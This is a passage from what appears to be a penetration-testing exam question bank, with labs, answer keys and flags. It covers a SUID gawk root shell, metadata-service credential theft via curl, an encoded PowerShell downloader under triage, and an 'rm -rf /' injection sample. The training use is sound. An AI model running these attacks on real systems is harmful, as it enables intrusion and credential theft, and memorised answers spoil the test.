          "Nordwind authorized privilege escalation on build02 as part of the engagement. You have shell as svc-audit with no sudo rights, but the SUID enumeration report from yesterday's recon is in your home directory, along with the team's escalation methodology notes. The flag sits at /root/flag.txt.",
        task:
          "Review the SUID report, identify the binary that is not part of the distro baseline, check it against the escalation methodology (GTFOBins-style), and use it to read the root flag.",
        format: "rtd{snake_case_words}",
        env: {
          host: "build02",
          user: "svc-audit",
          os: "Ubuntu 22.04 LTS",
          motd: "build02 — build server | baseline drift is monitored (allegedly)",
          files: {
            "/home/svc-audit/suid-report.txt":
              "SUID/SGID enumeration — 2025-03-10\n" +
              "command: find / -perm -6000 -type f 2>/dev/null\n\n" +
              "/usr/bin/sudo\n" +
              "/usr/bin/passwd\n" +
              "/usr/bin/mount\n" +
              "/usr/bin/umount\n" +
              "/usr/bin/chfn\n" +
              "/usr/bin/newgrp\n" +
              "/usr/bin/gawk   <<<< NOT in the distro baseline!\n" +
              "/usr/lib/openssh/ssh-keysign\n",
            "/home/svc-audit/methodology.md":
              "# privesc methodology (team standard)\n" +
              "1. sudo -l\n" +
              "2. SUID enumeration -> diff against distro baseline -> GTFOBins\n" +
              "3. capabilities: getcap -r / 2>/dev/null\n" +
              "4. cron jobs + writable script paths\n" +
              "5. kernel version vs known exploits\n\n" +
              "GTFOBins note: SUID interpreters (awk/gawk family) run anything\n" +
              "passed to system() as the file's owner. Test form:\n" +
              "  awk 'BEGIN {system(\"id\")}'\n",
            "/home/svc-audit/notes.txt":
              "build02 engagement notes:\n" +
              "- flag at /root/flag.txt (root-only)\n" +
              "- svc-audit has NO sudo (verified, do not retry)\n" +
              "- yesterday's suid report is attached — one entry stands out\n",
            "/etc/passwd":
              "root:x:0:0:root:/root:/bin/bash\n" +
              "daemon:x:1:1:daemon:/usr/sbin:/usr/sbin/nologin\n" +
              "svc-audit:x:1002:1002:audit role:/home/svc-audit:/bin/bash\n" +
              "buildsvc:x:1003:1003:build service:/opt/build:/bin/false\n",
            "/var/log/auth.log":
              "Mar 10 08:14:22 build02 sudo: svc-audit : user NOT in sudoers ; TTY=pts/1\n" +
              "Mar 10 08:15:02 build02 su: FAILED su for root by svc-audit\n" +
              "Mar 10 08:41:55 build02 sshd: Accepted publickey for svc-audit from 10.10.1.50\n",
          },
          commands: {
            awk:
              "/bin/sh -p$ id\n" +
              "uid=0(root) gid=0(root) groups=0(root)\n" +
              "/bin/sh -p$ cat /root/flag.txt\n" +
              "rtd{suid_awk_gives_root}\n" +
              "/bin/sh -p$ exit",
            gawk:
              "/bin/sh -p$ id\n" +
              "uid=0(root) gid=0(root) groups=0(root)\n" +
              "/bin/sh -p$ cat /root/flag.txt\n" +
              "rtd{suid_awk_gives_root}\n" +
              "/bin/sh -p$ exit",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{suid_awk_gives_root}"],
        explain:
          "The SUID diff is the whole game: every other entry in the report is distro-baseline, but /usr/bin/gawk is not — and a SUID interpreter is a direct root shell, because anything passed to its system() call (awk 'BEGIN {system(\"/bin/sh -p\")}') inherits the file owner's identity. The methodology is deliberately boring: enumerate, diff, check against GTFOBins, exploit — which is why it works. Remediation is one line: remove the SUID bit from gawk and find out who set it and when.",
      },
    },
    // ---- Q46 lab networking modes ----
    {
      idx: 46,
      type: "mcq",
      domain: "Virtualization & Containers",
      points: 10,
      prompt:
        "Your attack lab guide insists the attack VM use a bridged or host-only adapter with a static address on a dedicated lab segment, never NAT. What is the technical reason?",
      options: [
        "Bridged mode dedicates more CPU to scanning throughput",
        "Bridged/host-only places the VM directly on the lab segment with its own routable address, so target VMs can connect back to listeners, pivots and relay attacks behave like production; NAT hides the VM behind the host address and breaks that peer-to-peer traffic",
        "NAT mode is only supported on Windows hosts and drops packets above 64 KB",
        "Bridged mode automatically encrypts VM-to-VM traffic with WPA2",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "In NAT mode the VM egresses through the host's stack — fine for outbound scans, fatal for anything that needs a stable peer address: reverse shells, SMB/NTLM relay to your listener, SMB server setups, or target VMs routing back to you. Bridged/host-only gives your VM a first-class address on the lab segment. It also cuts the other way: bridged onto the corporate LAN by accident is a classic way to attack production from a lab — keep lab segments physically or virtually isolated.",
      },
    },
    // ---- Q47 multi: T1003 sub-techniques ----
    {
      idx: 47,
      type: "multi",
      domain: "Tooling & Methodology",
      points: 10,
      prompt:
        "Mapping activity to MITRE ATT&CK — which three of these are sub-techniques of OS Credential Dumping (T1003)?",
      options: [
        "LSASS Memory (T1003.001)",
        "Kerberoasting (T1558.003)",
        "Security Account Manager (T1003.002)",
        "LLMNR/NBT-NS Poisoning (T1557.001)",
        "/etc/passwd and /etc/shadow (T1003.008)",
      ],
      answer: {
        type: "multi",
        idxs: [0, 2, 4],
        explain:
          "T1003's sub-techniques are the direct dump-and-read primitives: LSASS Memory (.001), the SAM database (.002) and /etc/passwd with /etc/shadow (.008) — each extracts credential material from where the OS keeps it. Kerberoasting (T1558.003, Steal or Forge Kerberos Tickets) forges/requests tickets rather than dumping stores, and LLMNR poisoning (T1557.001) is an adversary-in-the-middle capture technique. All five feed credential abuse, but only three are credential DUMPING — and ATT&CK precision is exactly what detection engineering depends on.",
      },
    },
    // ---- Q48 tool for the job ----
    {
      idx: 48,
      type: "mcq",
      domain: "Tooling & Methodology",
      points: 10,
      prompt:
        "You recovered an NTLM hash from a memory dump and want to recover the plaintext offline at GPU speed. Which tool and invocation fits?",
      options: [
        "hydra with the hash as the login target — it parallelizes credential testing",
        "responder run in analyze mode to re-derive the plaintext from the challenge",
        "hashcat -m 1000 against a wordlist and rule set — offline cracking of the NT hash on your GPU rig",
        "nmap --script smb-brute pointed at the original host to brute-force the account",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Hashcat cracks hashes offline: mode 1000 is raw NTLM, and GPU rigs test billions of candidates per second against your wordlist and rules without generating a single packet at the target. Hydra is an ONLINE brute-forcer (it needs a live service and will lock accounts), responder CAPTURES hashes rather than reversing them, and smb-brute is an online attack that broadcasts your intentions to every sensor. Offline first, online only when nothing else remains — that order is fundamental OPSEC and methodology.",
      },
    },
    // ---- Q49 scenario: counting filtered ports ----
    {
      idx: 49,
      type: "scenario",
      domain: "Tooling & Methodology",
      points: 20,
      prompt:
        "HANDS-ON — Read the nmap result from the range's application segment and count what the firewall is silently dropping.",
      scenario: {
        brief:
          "You ran a TCP scan against the app host 10.10.20.15 from the range network. The output below is unedited. Ports that answer RST are closed; ports that never answer are consistent with a firewall dropping the probes.",
        artifacts: [
          {
            name: "nmap output",
            body:
              "Starting Nmap 7.94 ( https://nmap.org )\n" +
              "Nmap scan report for 10.10.20.15\n" +
              "Host is up (0.0011s latency).\n" +
              "PORT     STATE     SERVICE\n" +
              "22/tcp   open      ssh\n" +
              "80/tcp   open      http\n" +
              "443/tcp  open      https\n" +
              "3306/tcp closed    mysql\n" +
              "5432/tcp closed    postgresql\n" +
              "8080/tcp filtered  http-proxy\n" +
              "9200/tcp filtered  elastic\n\n" +
              "Nmap done: 1 IP address (1 host up) scanned in 2.41 seconds",
          },
        ],
        task:
          "How many of the LISTED ports are in the filtered state — the state consistent with a device silently dropping probes rather than the host answering RST?",
        format: "A number (e.g. `3`).",
      },
      answer: {
        type: "input",
        accepted: ["2", "two"],
        explain:
          "Two listed ports — 8080 and 9200 — are filtered: nmap sent the probe, nothing came back, which is the signature of a firewall drop (or an ACL-rejected packet that dies silently). Closed (3306, 5432) means the host itself answered RST, i.e. reachable but nothing listening; open (22, 80, 443) means SYN-ACK came back. The distinction drives the report: 'closed' is a host fact, 'filtered' is a network control between you and the host worth mapping.",
      },
    },
    // ---- Q50 SMB signing blocks relay ----
    {
      idx: 50,
      type: "mcq",
      domain: "Windows Fundamentals",
      points: 10,
      prompt:
        "You are preparing an NTLM relay attack (captured authentication relayed to a file server). Which target configuration actually blocks the relay?",
      options: [
        "The file server has SMB signing required — the relayed session cannot establish a signed channel, so the authentication is rejected",
        "The file server listens on 445 only, with NetBIOS over TCP/IP disabled",
        "The file server runs Windows Firewall with the File and Printer Sharing rule scoped to the local subnet",
        "SMBv1 is disabled on the file server, forcing SMB2 dialect negotiation",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "NTLM relay works by completing the victim's authentication with the target server; if the target REQUIRES SMB signing, the session setup must be cryptographically signed with a key derived during authentication — which the relay, not possessing the victim's credential material, cannot produce, and the connection fails. Port choice (option 2) is irrelevant to the relay, a subnet-scoped firewall rule only changes reachability, and disabling SMBv1 hardens the protocol but does not stop relayed NTLM. The standard hardening trio: require signing, enable EPA on LDAP, and treat NTLMv1 anywhere as an incident.",
      },
    },
    // ---- Q51 escape likelihood ----
    {
      idx: 51,
      type: "mcq",
      domain: "Virtualization & Containers",
      points: 10,
      prompt:
        "A client's architecture review asks which escape class is more likely on a typical estate and why. What is the accurate answer?",
      options: [
        "VM escapes — hypervisors are older codebases with more accumulated bugs",
        "Both are equally likely, because containers and VMs share the same kernel attack surface",
        "Neither ever happens on systems that receive security patches",
        "Container breakouts — they most often stem from misconfiguration (privileged mode, socket mounts, hostPath volumes) rather than exotic bugs, while VM escapes require rare hypervisor-class vulnerabilities",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "In practice, container 'escapes' are usually misconfiguration: --privileged, a mounted docker.sock, or a writable hostPath — all of which hand the container host-equivalent power without any bug. Escaping a VM means defeating a hypervisor (a ring -1 vulnerability), a far rarer and more expensive class. Note the phrasing of option 2: containers and VMs do NOT share a kernel attack surface — that difference is the entire answer.",
      },
    },
    // ---- Q52 static salt leak ----
    {
      idx: 52,
      type: "mcq",
      domain: "Applied Cryptography",
      points: 10,
      prompt:
        "While reviewing /etc/shadow on a range host you see:\n\n`m.hart:$6$Qk.z8wNs$o3vYHq1mRZc8uJb4Xw9LdTg0pKf2SaE5MnB7yUxHvJk4Cd6OiPq9RtLwZuA3eB5VhGy8NxM1cTfD0sKpJeRlY7:19876:0:99999:7:::`\n`s.weber:$6$Qk.z8wNs$o3vYHq1mRZc8uJb4Xw9LdTg0pKf2SaE5MnB7yUxHvJk4Cd6OiPq9RtLwZuA3eB5VhGy8NxM1cTfD0sKpJeRlY7:19876:0:99999:7:::`\n\nThe two password fields are byte-identical. What does this prove?",
      options: [
        "Both accounts were created in the same second — the shadow timestamps are identical",
        "The salt is static across users AND both users chose the same password — identical salt + identical password = identical hash, so anyone who can read the file learns that these two users share credentials",
        "SHA-512 produced a collision — theoretically possible and finally observed in the wild",
        "One account is a disabled alias of the other; only one is a real login",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "The hash input is salt + password, so identical output requires identical input on both counts: same salt (visible in the $6$Qk.z8wNs$ field — the giveaway of a static, hardcoded salt) and same password. A correct per-user random salt would make even identical passwords produce different hashes. SHA-512 collisions are not a practical explanation for an identical 86-character digest. The report writes itself: static salt defeats the purpose of salting and leaks password-sharing patterns.",
      },
    },
    // ---- Q53 UID 0 backdoor ----
    {
      idx: 53,
      type: "mcq",
      domain: "Linux Internals",
      points: 10,
      prompt:
        "While auditing /etc/passwd on a compromised range host you find: `helpdesk2:x:0:0::/root:/bin/bash`. What is this line?",
      options: [
        "A service account for the ticketing system — the empty GECOS field disables interactive login",
        "A typo — useradd refuses to create accounts with UID 0 unless it is literally named root",
        "A root-equivalent backdoor account: UID 0 means every action it takes runs with full root privileges, while the innocuous name hides it from a naive grep for 'root'",
        "An account restricted to helpdesk hours through the shadow expiry fields",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "The kernel checks the UID number, not the account name: anything with UID 0 is root, full stop. An attacker (or a lazy admin) adding helpdesk2 with UID 0 creates a password-protected root login that survives root password changes and evades casual review. The remediation is to remove the account and hunt for how it got there — /var/log/auth.log and the shadow change date tell the story. Login shell and GECOS have nothing to do with it, and useradd will happily create it with -o -u 0.",
      },
    },
    // ---- Q54 origin behind CDN ----
    {
      idx: 54,
      type: "mcq",
      domain: "Networking & Protocols",
      points: 10,
      prompt:
        "The client's public portal sits behind a CDN, and you need the true origin IP for the authorized test. Which approach actually works?",
      options: [
        "Passive historical sources — DNS history and certificate transparency records from before the CDN migration (e.g., SecurityTrails, crt.sh history), plus scanning likely origin ranges for the vhost; origins frequently keep stale DNS or legacy certificates",
        "Sending oversized packets until the CDN's buffer overflows and leaks the backend address in an error page",
        "Reading the HTTP Via header, which RFC standards require CDNs to populate with the origin address",
        "Registering a lookalike domain and waiting for the origin server to connect to it",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Origins leak through their past: pre-CDN DNS records, certificates issued for the origin hostname, forgotten subdomains (origin., direct., old.) and mail servers on the same range. Favicon-hash scanning of candidate ranges is the modern extension of the same idea. Via is optional and rarely carries origin addresses, and nothing in option 2 or 4 is a real mechanism. The lesson for the client: lock the origin to CDN IP ranges, rotate stale DNS, and stop issuing public certificates for the origin hostname.",
      },
    },
    // ---- Q55 practical: cron + metadata leak ----
    {
      idx: 55,
      type: "practical",
      domain: "Scripting & Automation",
      points: 30,
      prompt:
        "PRACTICAL LAB — A root cron job pulls configuration using credentials from the cloud metadata service. Reproduce the script's request chain and capture the leaked role token.",
      practical: {
        brief:
          "Nordwind's deploy-01 node runs a config pull every 10 minutes as root. The script is world-readable, and rumor says the instance role it uses is massively over-privileged. Anyone on the host who can reach the link-local metadata service gets the same credentials the script does — reproduce the script's calls and see exactly what leaks.",
        task:
          "Trace the root cron job, read the pull script, replay its metadata requests with curl, and recover the session token the role hands out.",
        format: "rtd{snake_case_words}",
        env: {
          host: "deploy-01",
          user: "deployer",
          os: "Ubuntu 22.04 LTS",
          motd: "deploy-01 — config pull node | pulls as root every 10 minutes",
          files: {
            "/etc/crontab":
              "# /etc/crontab: system-wide crontab\n" +
              "SHELL=/bin/sh\n" +
              "17 *    * * *   root    cd / && run-parts --report /etc/cron.hourly\n" +
              "*/10 *  * * *   root    /opt/deploy/pull.sh >> /var/log/deploy.log 2>&1\n",
            "/opt/deploy/pull.sh":
              "#!/bin/bash\n" +
              "# pull latest config from the instance role and ship it to the config service\n" +
              "CREDS=$(curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/deploy-role)\n" +
              "TOKEN=$(echo \"$CREDS\" | grep -o '\"Token\"[ :]*\"[^\"]*\"' | cut -d'\"' -f4)\n" +
              "curl -s -H \"X-Deploy-Token: $TOKEN\" http://config.internal.example/v2/pull\n" +
              "exit 0\n",
            "/home/deployer/README.md":
              "deploy-01 onboarding\n" +
              "===================\n" +
              "- a root cron job pulls config every 10 minutes (see /etc/crontab)\n" +
              "- the pull script is /opt/deploy/pull.sh — readable by everyone\n" +
              "- rumor: the instance role is over-privileged. replay what the script\n" +
              "  asks the metadata service for and you will see exactly what the\n" +
              "  instance hands out to anyone local who asks.\n",
            "/var/log/deploy.log":
              "2025-03-11 04:10:02 config pull: 200 OK (v2)\n" +
              "2025-03-11 04:20:02 config pull: 200 OK (v2)\n" +
              "2025-03-11 04:30:02 config pull: 200 OK (v2)\n",
            "/home/deployer/notes.md":
              "# deploy notes\n" +
              "- config service requires the X-Deploy-Token header — comes from the role\n" +
              "- metadata service base: http://169.254.169.254/latest/meta-data/\n" +
              "- the script shows the exact curl lines it uses; copy them exactly\n",
          },
          commands: {
            curl:
              "curl: no URL specified — pass a URL (the deploy script shows the exact one it calls)",
            "curl http://169.254.169.254/": "latest\n",
            "curl -s http://169.254.169.254/": "latest\n",
            "curl http://169.254.169.254/latest/meta-data/":
              "ami-id\nami-launch-index\nhostname/\ninstance-id\ninstance-type\niam/\nlocal-ipv4\npublic-ipv4\n",
            "curl -s http://169.254.169.254/latest/meta-data/":
              "ami-id\nami-launch-index\nhostname/\ninstance-id\ninstance-type\niam/\nlocal-ipv4\npublic-ipv4\n",
            "curl http://169.254.169.254/latest/meta-data/iam/": "security-credentials/\n",
            "curl -s http://169.254.169.254/latest/meta-data/iam/": "security-credentials/\n",
            "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/": "deploy-role\n",
            "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/": "deploy-role\n",
            "curl http://169.254.169.254/latest/meta-data/iam/security-credentials/deploy-role":
              "{\n" +
              "  \"Code\" : \"Success\",\n" +
              "  \"LastUpdated\" : \"2025-03-11T04:10:01Z\",\n" +
              "  \"Type\" : \"AWS-HMAC\",\n" +
              "  \"AccessKeyId\" : \"ASIAEXAMPLEDEPLOY01\",\n" +
              "  \"SecretAccessKey\" : \"wJalrXUtnFEMIexampleNotARealKey00\",\n" +
              "  \"Token\" : \"rtd{imds_role_token_leak}\",\n" +
              "  \"Expiration\" : \"2025-03-11T10:29:47Z\"\n" +
              "}",
            "curl -s http://169.254.169.254/latest/meta-data/iam/security-credentials/deploy-role":
              "{\n" +
              "  \"Code\" : \"Success\",\n" +
              "  \"LastUpdated\" : \"2025-03-11T04:10:01Z\",\n" +
              "  \"Type\" : \"AWS-HMAC\",\n" +
              "  \"AccessKeyId\" : \"ASIAEXAMPLEDEPLOY01\",\n" +
              "  \"SecretAccessKey\" : \"wJalrXUtnFEMIexampleNotARealKey00\",\n" +
              "  \"Token\" : \"rtd{imds_role_token_leak}\",\n" +
              "  \"Expiration\" : \"2025-03-11T10:29:47Z\"\n" +
              "}",
            "curl http://config.internal.example/v2/pull": "401: X-Deploy-Token header required\n",
            "curl -s http://config.internal.example/v2/pull": "401: X-Deploy-Token header required\n",
          },
        },
      },
      answer: {
        type: "input",
        accepted: ["rtd{imds_role_token_leak}"],
        explain:
          "The chain: /etc/crontab points at /opt/deploy/pull.sh, the script curls the link-local metadata service for the deploy-role credentials, and the response hands out the full session credential set — including the session Token, which is the flag here. The root cron context matters only for the story: ANY local user can replay the same request, which is why IMDSv2 (token-required, hop-limit 1) and least-privilege roles are the required fixes, plus a role that can do nothing but read one config object.",
      },
    },
    // ---- Q56 python subprocess ----
    {
      idx: 56,
      type: "mcq",
      domain: "Scripting & Automation",
      points: 10,
      prompt:
        "Your reporting tool takes a target string from a web form and shells out to run `nmap -sV <target>`. Which Python call is safe against command injection?",
      options: [
        "os.system(\"nmap -sV \" + target) — simple, readable and therefore auditable",
        "subprocess.run(\"nmap -sV \" + target, shell=True) — the subprocess module sanitizes the string",
        "os.popen(\"nmap -sV \" + base64.b64encode(target)) — base64 neutralizes metacharacters",
        "subprocess.run([\"nmap\", \"-sV\", target]) — argument-list form with no shell, so the target is passed to nmap as a single argument and cannot inject commands",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "With the list form and no shell=True, execve receives exactly three arguments and the kernel never parses metacharacters — a target of `127.0.0.1; rm -rf /` becomes a (failing) nmap argument, not two commands. Every string-form call shown runs a shell that happily honors ;, && and backticks; subprocess.run is only safe when you decline the shell and build an argv list. This exact bug class is why 'shell=True with f-strings' is a standing item in code review checklists.",
      },
    },
    // ---- Q57 multi: NTLM vs Kerberos ----
    {
      idx: 57,
      type: "multi",
      domain: "Windows Fundamentals",
      points: 10,
      prompt: "Which three statements about NTLM and Kerberos in an Active Directory domain are TRUE?",
      options: [
        "NTLMv2 is a challenge-response exchange — neither the password nor its hash ever crosses the wire, only a derived response",
        "In Kerberos, a client authenticates once to the KDC and receives a TGT, which it then presents to obtain per-service tickets",
        "Pass-the-hash works directly against Kerberos, because the TGT is derived from the NT hash without a secret exchange",
        "A golden ticket is a forged TGT signed with the KRBTGT account's key — valid for any user and service in the domain until the KRBTGT password is rotated (twice)",
        "Modern Windows domains prefer NTLM authentication over Kerberos by default",
      ],
      answer: {
        type: "multi",
        idxs: [0, 1, 3],
        explain:
          "NTLMv2 sends only HMAC-derived responses to a server challenge; Kerberos centralizes authentication in the KDC with the TGT/TGS flow; and a golden ticket is exactly a TGT forged with the KRBTGT key (its fix is the famous double rotation, because the old key remains valid in the password history). Option 3 is the subtle one: pass-the-hash is an NTLM attack — using an NT hash with Kerberos requires converting it to a TGT first ('overpass-the-hash'), and option 4 is backwards: Kerberos is the default when both sides support it.",
      },
    },
    // ---- Q58 ECB pattern leak ----
    {
      idx: 58,
      type: "mcq",
      domain: "Applied Cryptography",
      points: 10,
      prompt:
        "A file server encrypts documents with a symmetric cipher. You notice two things: (1) two versions of the same letter differ in exactly 3 of 40 ciphertext blocks, and (2) an encrypted image file visibly shows the outline of the company logo in its ciphertext. Which mode is in use?",
      options: [
        "CBC with a random per-file IV",
        "ECB — identical plaintext blocks encrypt to identical ciphertext blocks, so structure and repetitions leak straight through (the classic ECB penguin)",
        "GCM with a unique nonce per file",
        "ChaCha20 with a per-file key",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "ECB encrypts each 16-byte block independently with the same key, so equal plaintext blocks produce equal ciphertext blocks — the changed salary edits exactly the blocks it touches, and the image's flat regions map to repeating ciphertext that renders the logo outline. Every modern mode (CBC/GCM/CTR) chains or mixes blocks so this leak disappears; ECB should never be used for structured data. This is a legitimate, high-value finding — pattern leakage alone can disclose document structure without breaking the key.",
      },
    },
    // ---- Q59 scenario: decode the scheduled task ----
    {
      idx: 59,
      type: "scenario",
      domain: "Windows Fundamentals",
      points: 20,
      prompt:
        "HANDS-ON — A scheduled task on a workstation runs an encoded PowerShell command. Decode it and identify the payload's destination.",
      scenario: {
        brief:
          "During endpoint triage on WKSTN-114 you find a logon-triggered scheduled task whose action is an encoded PowerShell command. Your analyst note reminds you that PowerShell's -EncodedCommand parameter expects Base64 of UTF-16LE text.",
        artifacts: [
          {
            name: "schtasks /query /tn OneDriveSync /v /fo list (excerpt)",
            body:
              "HostName:      WKSTN-114\n" +
              "TaskName:      \\OneDriveSync\n" +
              "Next Run Time: At logon time\n" +
              "Status:        Ready\n" +
              "Task To Run:   powershell.exe -nop -w hidden -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQAIABOAGUAdAAuAFcAZQBiAEMAbABpAGUAbgB0ACkALgBEAG8AdwBuAGwAbwBhAGQAUwB0AHIAaQBuAGcAKAAnAGgAdAB0AHAAOgAvAC8AdQBwAGQAYQB0AGUALQBzAHYAYwAuAGUAeABhAG0AcABsAGUALwBwAC4AcABzADEAJwApAA==\n" +
              "Run As User:   WKSTN-114\\dev.marcus",
          },
          {
            name: "analyst note",
            body:
              "Reminder for the new folks:\n" +
              "- -enc / -EncodedCommand takes Base64 of the UTF-16LE bytes of the\n" +
              "  script text (not ASCII!) — decode accordingly.\n" +
              "- IEX = Invoke-Expression. The payload is a downloader one-liner.\n" +
              "- Cite the destination host in the IOC handoff.\n",
          },
        ],
        task:
          "Decode the encoded command and submit ONLY the FQDN the payload downloads from.",
        format: "The hostname alone, lowercase.",
      },
      answer: {
        type: "input",
        accepted: ["update-svc.example"],
        explain:
          "Decoding the Base64 as UTF-16LE yields: IEX (New-Object Net.WebClient).DownloadString('http://update-svc.example/p.ps1') — a classic downloader that executes whatever p.ps1 returns. The tell-tale pattern is -nop -w hidden -enc: no profile, hidden window, encoded payload. Decoding as ASCII/UTF-8 produces interleaved null bytes — that garbled output is the reminder that PowerShell encodes UTF-16LE. The IOC to publish: update-svc.example, the scheduled task path, and the Run As user for scope of compromise.",
      },
    },
    // ---- Q60 PID namespace ----
    {
      idx: 60,
      type: "mcq",
      domain: "Virtualization & Containers",
      points: 10,
      prompt:
        "Inside a default Docker container, `ps aux` shows only two processes — the entrypoint and ps itself. The host runs hundreds. Why?",
      options: [
        "The container's cgroup CPU quota starves other processes out of the listing",
        "The host kernel deliberately lies to containers about the process table",
        "PID namespace isolation — the container has its own process-ID space, so host processes are not visible inside it; --pid=host would merge them",
        "/proc is mounted read-only in standard images, filtering the output",
      ],
      answer: {
        type: "mcq",
        idx: 2,
        explain:
          "Namespaces are the isolation primitive: a fresh PID namespace starts numbering at 1 (the entrypoint) and simply has no view of PIDs outside it. ps reads /proc, and the container's /proc reflects its namespace. This is also why --pid=host and privileged mode are dangerous — sharing the host PID namespace exposes host process lists (and, paired with ptrace access, host process memory). Cgroups limit resources; they never hide processes.",
      },
    },
    // ---- Q61 data destruction ----
    {
      idx: 61,
      type: "mcq",
      domain: "Rules of Engagement & Law",
      points: 10,
      prompt:
        "The engagement ended and the report was delivered. Three weeks later your delivery lead asks you to keep the captured credential file \"in case the client wants a re-test\". What is the correct action?",
      options: [
        "Follow the contract's data-destruction clause: securely destroy or return all engagement data by the agreed date, document the destruction, and capture fresh credentials on any future re-test",
        "Keep the file — anything captured on the client's systems is implicitly theirs to store wherever convenient",
        "Keep it encrypted indefinitely; re-tests are cheaper with valid credentials",
        "Email the credential file to the client's CISO for safekeeping — once sent, your obligation is met",
      ],
      answer: {
        type: "mcq",
        idx: 0,
        explain:
          "Engagement contracts define retention and destruction for exactly this scenario: captured credentials are a liability the moment the engagement closes, and holding them past the destruction date breaches the agreement you signed. Re-tests start with fresh capture — old credentials are likely stale anyway and using them would be an unauthorized new engagement. Option 4 merely relocates the breach: sending secrets over email to a mailbox you do not control is its own finding.",
      },
    },
    // ---- Q62 scenario: DNS exfil decode ----
    {
      idx: 62,
      type: "scenario",
      domain: "Networking & Protocols",
      points: 20,
      prompt:
        "HANDS-ON — A range host is beaconing odd subdomains to the local resolver. Decode the tunneled data and recover the exfiltrated keyword.",
      scenario: {
        brief:
          "The Nordwind range DNS resolver logged repeated queries with long numeric labels from host 10.10.5.103. The SOC suspects DNS tunneling — data smuggled inside query labels — and needs the decoded keyword for the IOC handoff. Labels concatenate left to right and are hex-encoded.",
        artifacts: [
          {
            name: "resolver query log (unbound, excerpt)",
            body:
              "2025-03-14T03:38:41 info: 10.10.5.103 query: 7361.7070.6869.7265.upd.nordwind-range.test. A IN\n" +
              "2025-03-14T03:38:52 info: 10.10.5.103 query: 7361.7070.6869.7265.upd.nordwind-range.test. AAAA IN\n" +
              "2025-03-14T03:39:10 info: 10.10.5.103 query: 7361.7070.6869.7265.upd.nordwind-range.test. A IN\n" +
              "2025-03-14T03:39:20 info: 10.10.5.103 query: portal.nordwind-range.test. A IN\n" +
              "2025-03-14T03:39:41 info: 10.10.5.103 query: cdn.nordwind-range.test. A IN\n",
          },
        ],
        task:
          "Decode the hex labels of the tunneled queries and submit the single ASCII keyword being exfiltrated.",
        format: "One word, lowercase.",
      },
      answer: {
        type: "input",
        accepted: ["sapphire"],
        explain:
          "The four labels concatenate to 7361 7070 6869 7265 → 7361707068697265, which hex-decodes to 'sapphire' (0x73='s', 0x61='a', 0x70='p'...). The repeated identical query is the tell: real lookups vary, tunneled beacons repeat their payload until the exfil completes. DNS tunneling works because almost every network resolves arbitrary external names — the countermeasures are query-length/frequency thresholds and egress DNS restriction to approved resolvers.",
      },
    },
    // ---- Q63 documenting persistence ----
    {
      idx: 63,
      type: "mcq",
      domain: "Reporting & Findings",
      points: 10,
      prompt:
        "Which statement about documenting persistence mechanisms during an engagement is correct?",
      options: [
        "Persistence is the client's problem to find during remediation — the report covers vulnerabilities only",
        "Document only the persistence you plan to remove yourself before the engagement ends; the rest is noise",
        "Persistence should never be installed on client systems, so there is nothing to document",
        "Every implanted artifact — accounts, SSH keys, cron entries, services, scheduled tasks — must be listed with its exact location and removal steps, because the client must be able to verify complete cleanup",
      ],
      answer: {
        type: "mcq",
        idx: 3,
        explain:
          "Anything you planted is your responsibility to disclose precisely: the client's remediation team will walk your list host by host to confirm nothing survives. An undocumented SSH key is an attacker-equivalent backdoor you left in a paying client's estate, and it is exactly what the cleanup-verification section of a professional report exists to prevent. If the RoE forbids persistence (option 3 is sometimes true), the report says so and confirms none was used.",
      },
    },
    // ---- Q64 executive summary ----
    {
      idx: 64,
      type: "mcq",
      domain: "Reporting & Findings",
      points: 10,
      prompt: "What belongs in a report's executive summary?",
      options: [
        "Full payload listings for every finding, so leadership sees the technical depth",
        "Business-level impact, overall risk posture, the top findings by risk, and the engagement scope and timeline — with technical detail in the body and appendices",
        "The complete raw tool output for each finding, appended as pages of terminal text",
        "An anonymized list of every employee who interacted with the phishing simulation",
      ],
      answer: {
        type: "mcq",
        idx: 1,
        explain:
          "The executive summary is written for people who allocate budget: what was tested, what the risk picture looks like, what the business consequences are, and what the top fixes are. Payloads, raw output and per-employee click lists are appendix material — the first two bury the message, and the third creates HR exposure that the scope of the report should never cover. A good exec summary drives remediation decisions in one page.",
      },
    },
    // ---- Q65 practical: hash crack + vault pivot ----
    {
      idx: 65,
      type: "practical",
      domain: "Applied Cryptography",
      points: 30,
      prompt:
        "PRACTICAL LAB — A leaked shadow excerpt, a crackable service-account password, and a config vault on a second host. Chain them and recover the vault flag.",
      practical: {
        brief:
          "During last week's config audit at Nordwind, a shadow excerpt was pulled from the config vault host vault-01 (10.10.30.22) and left on your range workstation, together with the team's cracking HOWTO. The vault account's password protects a local encrypted archive containing this engagement's flag. Your rig and the wordlist are ready.",
        task:
          "Crack the vaultop hash using the noted tool invocation, use the recovered password to reach vault-01 as vaultop, and decrypt the archive to obtain the flag.",
        format: "rtd{snake_case_words}",
        env: {
          host: "vault-jmp",
          user: "op",
          os: "Kali 2024.4",
          motd: "vault-jmp — range workstation | cracking rig + wordlists in /opt/tools",
          files: {
            "/home/op/loot/shadow-excerpt.txt":
              "root:$6$rounds=656000$zR9.fKq2$Yw8xLm3NpQ7vRtKd1Jh5ZcXb2Vn9Gs4Tf6Ue0WqAyHr7OlPdIuMkCnBvXzS1lEwGf4Tq9Rh2NvB5CxJm8KsDpUe:19876:0:99999:7:::\n" +
              "vaultop:$6$rounds=656000$Xm2p9.Kq7$tN4wZr8Qv1Xc5Bm9Jk3Ld7Hf2Gy6Es0Oa5Pu9It3Rw7Yq1Zc4Vb8Nn2Mx6Kd0Jh5Gf9Ss3Qw7Er1Tt:19876:0:99999:7:::\n",
            "/home/op/loot/HOWTO.txt":
              "HOWTO — from shadow to vault\n" +
              "=============================\n" +
